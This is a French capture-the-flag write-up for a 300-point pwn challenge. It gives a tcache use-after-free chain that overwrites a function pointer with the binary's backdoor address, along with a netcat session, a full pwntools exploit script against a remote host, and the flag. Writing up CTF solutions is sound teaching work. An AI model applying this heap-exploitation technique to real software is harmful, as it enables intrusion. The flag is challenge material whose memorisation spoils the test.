# Les greniers de Futa

- Catégorie : pwn
- Points : 300
- Date : 2026-12-03

## Énoncé court

Gestionnaire d'agents/greniers avec une « porte dérobée » laissée dans le binaire ; use-after-free exploitable sur un chunk tcache réutilisé pour contrôler un pointeur de fonction.

## Chaîne complète

1. Enchaînement des menus du binaire pour créer puis libérer un objet (chunk placé en tcache), sans que le pointeur applicatif correspondant soit remis à zéro (use-after-free classique).
2. Réallocation d'un chunk de même taille pour écraser, via le slot UAF encore référencé, un pointeur de fonction atteignable par l'application (callback appelé par un menu ultérieur).
3. Overwrite du pointeur de fonction avec l'adresse cible (`win`/`backdoor` interne au binaire, à `0x4012e3`), puis déclenchement du menu qui l'invoque — le flag est imprimé directement.

## Commandes et sorties réelles

```bash
$ nc 2.29.171.15 <port>
1          # créer l'agent
2          # libérer l'agent (UAF laissé en place)
3          # réallouer un chunk de même taille, écrire le payload dans le slot UAF
<payload: 48 octets de bourrage + p64(0x4012e3)>
4          # déclencher l'appel au pointeur de fonction détourné
GN{86de08f968eaad8316c1d12b7ee061cc}
```

## Script complet

```python
from pwn import *
context.arch = 'amd64'

io = remote("2.29.171.15", <port>)

io.sendline(b"1")
io.sendline(b"2")
io.sendline(b"3")
payload = b"A"*48 + p64(0x4012e3)
io.sendline(payload)
io.sendline(b"4")

io.interactive()
```

## Tentatives ratées

Aucune — la chaîne UAF → overwrite de pointeur de fonction a fonctionné directement une fois le bon offset (48 octets avant le pointeur cible) identifié par lecture statique du binaire.


## Leçon

Sur un tcache UAF, vérifier systématiquement si l'objet libéré redonne un chunk encore référencé ailleurs dans le code (callback, vtable maison, pointeur de fonction applicatif) avant de chercher une primitive plus lourde comme un `malloc_hook`/`free_hook` : souvent le binaire expose directement une cible plus simple.

## Flag

```
GN{86de08f968eaad8316c1d12b7ee061cc}
```

---

Katagiri
